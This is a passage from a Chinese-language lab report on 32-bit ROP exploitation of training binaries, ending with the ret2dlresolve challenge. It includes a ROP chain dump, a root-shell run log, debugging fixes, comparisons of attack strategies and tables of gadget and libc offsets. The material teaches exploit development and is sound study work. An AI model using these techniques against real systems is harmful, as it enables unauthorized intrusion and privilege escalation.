0x0004: 0x804836a add esp, 8; pop ebx; ret
0x0008: 0x0        arg0
0x000c: 0x804ae00  arg1            ← 伪造结构写入地址
0x0010: 0x2c       arg2
0x0014: 0x8048370  [plt_init] system(0x804ae24)   ← PLT0
0x0018: 0x2af8     [dlresolve index]             ← 假重定位下标
0x001c: b'haaa'    <return address>
0x0020: 0x804ae24  arg0                          ← "/bin/sh"
```

两个容易踩的坑：

1. **`read` 的第三个参数必须显式给**。仓库里原来的 `exploit.py` 写的是
   `rop.read(0, dl.data_addr)`（老版本 pwntools 会补默认长度），
   在 pwntools 4.13.1 下会只压 2 个参数，导致 `read(0, 0x804ae00, 0x8048370)`：
   长度被当成 `PLT0` 的地址（≈134 MB），整段地址空间越界 → `read` 返回 `EFAULT`，
   伪造结构根本没写进去，随后链接器断言失败：

   ```
   read(0,0x804ae00,134513520) = -1 errno=14 (Bad address)
   Inconsistency detected by ld.so: dl-runtime.c:63: _dl_fixup:
   Assertion `ELFW(R_TYPE)(reloc->r_info) == ELF_MACHINE_JMP_SLOT' failed!
   ```

   改成 `rop.read(0, dl.data_addr, len(dl.payload))` 即可。

2. **伪造结构为什么要放在偏移 256 之后**：`vuln()` 的 `read` 一次只吃 256 字节，
   前 256 字节已经装满了"溢出 + ROP 链"；把伪造结构放在 256 之后，它留在管道里，
   正好被链上的 `read(0, 0x804ae00, 44)` 读进 bss —— 一次 `sendline` 完成两段输入。

### 8.5 同一道题的三种打法对比

拿到一道"没有 `system`、没有 `/bin/sh`、也没有现成泄露点"的题，至少有下面三条路。
下面是对本题条件的分析（其中方案 A、C 未在仓库中实现，只作为思路比较）：

| 方案 | 前提 | 需要提前知道的信息 | 典型失败模式 |
| --- | --- | --- | --- |
| A：`write` 泄露 → 回 `vuln` → ret2libc | 有输出函数，且能跳回一个可再次溢出的入口 | `write@got`、`vuln` 地址、目标机 libc | 泄露 4 字节后要二次交互；libc 版本不符时"泄露对、提权错"，极难发现 |
| B：ret2dlresolve（本题采用） | Partial RELRO + 可写内存 + 已知 `PLT0` / `JMPREL` | 只需 ELF 头（非 PIE 直接读） | 伪造字段错一位就断言失败；Full RELRO 下完全不可用 |
| C：ret2plt | 二进制里已经有 `system@plt`（或能调用的 `system` 桩） | 仅 `system@plt` 与字符串 | 本题没有 `system@plt`，**直接不成立** |

方案 A 在这题其实**同样可行**：`write` 是导入函数，可以构造
`write(1, write@got, 4)` 泄露真实地址，再返回 `vuln` 打第二轮。
之所以仍选 B，是因为：

- B **不需要知道 libc 版本**，换一台机器也不用改偏移；
- B 一次交互走完，录屏演示时不会出现"第二段输入没跟上"的时序问题；
- 但 B 对 ELF 元数据的正确性要求更高，第一次跑通常要对着 `strace` 调。

所以 A 与 B 不是"替代"关系而是"取舍"：**有泄露能力时，泄露更省事；拿不到泄露能力时，
dlresolve 是唯一的纯用户态出路**。方案 C 则说明一件事——题目的可用性首先是
"二进制里有什么"，其次才是"能造什么"。

### 8.6 结果与讨论

运行：

```
$ python3 exploits/ret2dlresolve.py PROVE=1
[+] 伪造结构写入地址 data_addr = 0x804ae00, 大小 44 字节
[+] __PWNED_RET2DLRESOLVE__
uid=0(root) gid=0(root) groups=0(root)
```

**为什么它比 ret2libc3 更"高级"**：

| 维度 | ret2libc3 | ret2dlresolve |
| --- | --- | --- |
| 依赖 | 需要能泄露 libc 的输出函数，且 libc 版本要匹配 | 只需要 PLT0 与一块可写内存 |
| 泄露 | 需要 | 不需要 |
| 版本绑定 | 强（偏移必须匹配） | 无（符号名交给链接器解析） |
| 本质 | 读 GOT 算地址 | 伪造重定位骗 `_dl_fixup` |

**迁移到真实题目时的注意点**：

- 需要 Partial RELRO（或 No RELRO）让 GOT 可写；Full RELRO 会 `BIND_NOW` 并在启动时把所有
  GOT 解析完、随后 `mprotect` 成只读，`PLT0` 那条路就直接失效（仓库里 `full-relro` 版本就是这样）；
- 需要有可写且足够大的区域放伪造结构（本题是 bss 尾部，因为 `read` 能写到 `0x804ae00`）；
- 需要知道 `JMPREL/STRTAB/SYMTAB` 的位置 —— 非 PIE 直接从 ELF 头读，PIE 则要先泄露基址；
- glibc 新版本对 `R_386_JMP_SLOT` 的类型检查仍在（断言里就能看到），
  所以伪造的 `r_info` 低 8 位必须是 7，且 `sym_index` 要落在假 `Elf32_Sym` 上。

### 8.7 小结

- 攻击面不只在"代码段"和"数据段"：**链接器读取的元数据（重定位表、符号表、字符串表）
  同样是程序输入**，而且它默认这些东西是可信的；
- 该攻击的限制很明确——Partial RELRO、一块可写内存、已知动态段地址，**三条缺一不可**，
  所以它不像 ret2text 那样"有溢出就能打"，必须先看清二进制条件；
- 复现的难点不在 payload 构造（pwntools 只有三行），而在**说清 `reloc_index = 0x2af8` 是怎么来的**。
  能把这个数推出来、并把 44 字节结构逐字段解释清楚，才算真的会了这道题。

---

---

## 9. 实验中的问题与解决

本实验真正花时间的是下面 5 个坑，每一个都是"看起来成功、实际上不对"的那类问题。

**① Apple Silicon 上无法直接 `gdb` 调试 32 位程序**

- 现象：`gdb ./challenges/ret2text/ret2text` 报 `Couldn't get registers: Input/output error`；
- 原因：32 位 ELF 在这台机器上由 qemu 转译运行，`ptrace` 不可用；
- 解决：改用 qemu 自带的 gdbstub —— `qemu-i386-static -g 1234 ./binary` 再
  `gdb-multiarch -ex "target remote :1234"`，封装成 `scripts/gdb32.sh`。

**② ret2shellcode 跳 `buf2` 必然 SIGSEGV**

- 现象：`checksec` 显示 `Stack: Executable`，但返回地址指向 `0x0804a080` 时进程直接挂掉；
- 原因：`GNU_STACK=RWE` 只说明**栈**可执行，`.bss` 所在的数据段仍是 `RW`；
  旧内核会给 32 位进程打上 `READ_IMPLIES_EXEC` 人格（所有可读页可执行），本环境不生效；
- 解决：`scripts/make_data_exec.py` 只给该 `PT_LOAD` 补 `PF_X`（RW → RWX），还原当年权限。

**③ ret2libc3 第二阶段必崩**

- 现象：第一阶段泄露值正常、`libc_base` 页对齐，第二阶段一进 `system` 就 SIGSEGV；
- 原因：`ret` 回 `main` 时栈对齐变了，`buf → 返回地址` 从 `0x70` 变成 `0x68`，
  用 0x70 会把保存的 ebp 地址截断；
- 解决：两阶段用不同偏移（讲义原版 `exploit.py` 的 112 / 104 也是这个道理）。

**④ ret2dlresolve 第一次跑不通**

- 现象：`read(0, 0x804ae00, 134513520) = -1 EFAULT`，随后
  `_dl_fixup: Assertion 'ELFW(R_TYPE)(reloc->r_info) == ELF_MACHINE_JMP_SLOT' failed`；
- 原因：`rop.read(0, addr)` 在 pwntools 4.13.1 下不补第三个参数，长度被当成 `PLT0` 的地址；
- 解决：显式写 `rop.read(0, addr, len(payload))`；用 `strace` 看返回值才定位到。

**⑤ pwntools 交互拿不到 shell 回显**

- 现象：`sendline(payload)` 之后紧接着发 `id`，只出现 printf 输出，没有 shell 结果；
- 原因：`gets` 的 stdio 缓冲把第二行一起读进用户态缓冲区，shell 的 stdin 里没有数据；
- 解决：发包后 `sleep(0.5)` 再发命令（脚本里已内置；交互模式手动输入不受影响）。

### 9.1 思考题

1. **为什么 32 位系统里 `ebp` 仍然是重要坐标？**
   因为大量指令是相对 `ebp` 取址的（如 `[ebp-8]`）；`esp` 会随 push/pop 动态变化，
   不适合做参照点。
2. **为什么 ROP 的 `ret` 恰好能当"调度器"？**
   `ret` 从栈顶取地址并跳转，同时 `esp += 4`，天然实现了"取下一个 gadget 地址"的语义，
   于是栈就变成了程序计数器序列。
3. **NX 之后为什么还有 ROP？**
   NX 只禁止"执行数据"，没禁止"把数据当返回地址"。ROP 复用可执行段里已有的
   `ret` 结尾片段，用数据（栈）驱动代码（text），体现冯·诺依曼结构"指令与数据同源"的弱点。
4. **ASLR 开启时本题哪些地址会变？**
   栈、libc、mmap 区会变；非 PIE 的 text/plt/got/bss 不变。所以除 ret2libc3 外的六道题可以写死地址，
   只有 ret2libc3 必须先泄露 libc。
5. **如果开了 Canary，怎么继续？**
   先泄露 canary（例如用 `puts` 打印未初始化的栈内容，或者格式化字符串），
   在 payload 中保留原值，再覆盖返回地址。

---

---

## 10. 总结

![七道题构成的 ROP 阶梯：每一级都在补上一级缺少的"要素"](figures/fig-ladder.png)

- 6 道基础题串起了 ROP 的完整阶梯：
  **复用现成调用 → 自己提供代码 → 自己提供系统调用 → 复用 libc 函数 → 自己补参数/字符串 → 自己泄露基址**；
- 高级题 ret2dlresolve 把攻击面从"数据"推进到"链接器"：**重定位表也是可以伪造的输入**，
  这体现了"任何被程序读取的元数据都可能是攻击面"；
- 工程上有三点体会：
  1. **偏移不是背下来的**，是从汇编 + 对齐规则推出来的（`(ebp & 0xf) + 0x68`）；
  2. **`checksec` 不等于运行时事实**，`.bss` 能否执行要看页权限与内核人格；
  3. **失败要能看到原因**：`gdb` 用不了就换 gdbstub，`read` 不生效就用 `strace` 看返回值，
     能定位的问题才叫"复现"。

---

---

## 附录 A：一键复现

```bash
./docker/build.sh
./docker/shell.sh
# 容器内：
python3 scripts/make_data_exec.py challenges/ret2shellcode/ret2shellcode \
        challenges/ret2shellcode/ret2shellcode_exec
bash scripts/recon.sh          # 体检：checksec / 反汇编 / 地址 / gadget
bash scripts/verify_all.sh     # 7 道题全部跑一遍，日志在 evidence/
```

---

```{=latex}
\newpage
```

## 附录 B：关键地址速查

| 题目 | 符号 / 数据 | 地址 |
| --- | --- | --- |
| 通用 | `buf` → 返回地址 | `0x70`（ret2libc3 第二阶段 `0x68`） |
| ret2text | `system("/bin/sh")` 片段 | `0x0804863a` |
| ret2shellcode | `buf2` | `0x0804a080` |
| ret2syscall | `pop eax; ret` / `pop ecx; pop ebx; ret` / `pop edx; ret` / `int 0x80` | `0x080bb196` / `0x0806eb91` / `0x0806eb6a` / `0x08049421` |
| ret2syscall | `"/bin/sh"` | `0x080be408` |
| ret2libc1 | `system@plt` / `"/bin/sh"` | `0x08048460` / `0x08048720` |
| ret2libc2 | `gets@plt` / `system@plt` / `pop ebx; ret` / `buf2` | `0x08048460` / `0x08048490` / `0x0804843d` / `0x0804a080` |
| ret2libc3 | `puts@plt` / `__libc_start_main@got` / `main` | `0x08048460` / `0x0804a024` / `0x08048618` |
| ret2libc3 | libc 偏移（glibc 2.35 i386） | `__libc_start_main=0x21560`，`system=0x48180`，`/bin/sh=0x1bd0d5` |
| ret2dlresolve | `PLT0` / `JMPREL` / 伪造结构地址 | `0x08048370` / `0x08048324` / `0x0804ae00` |
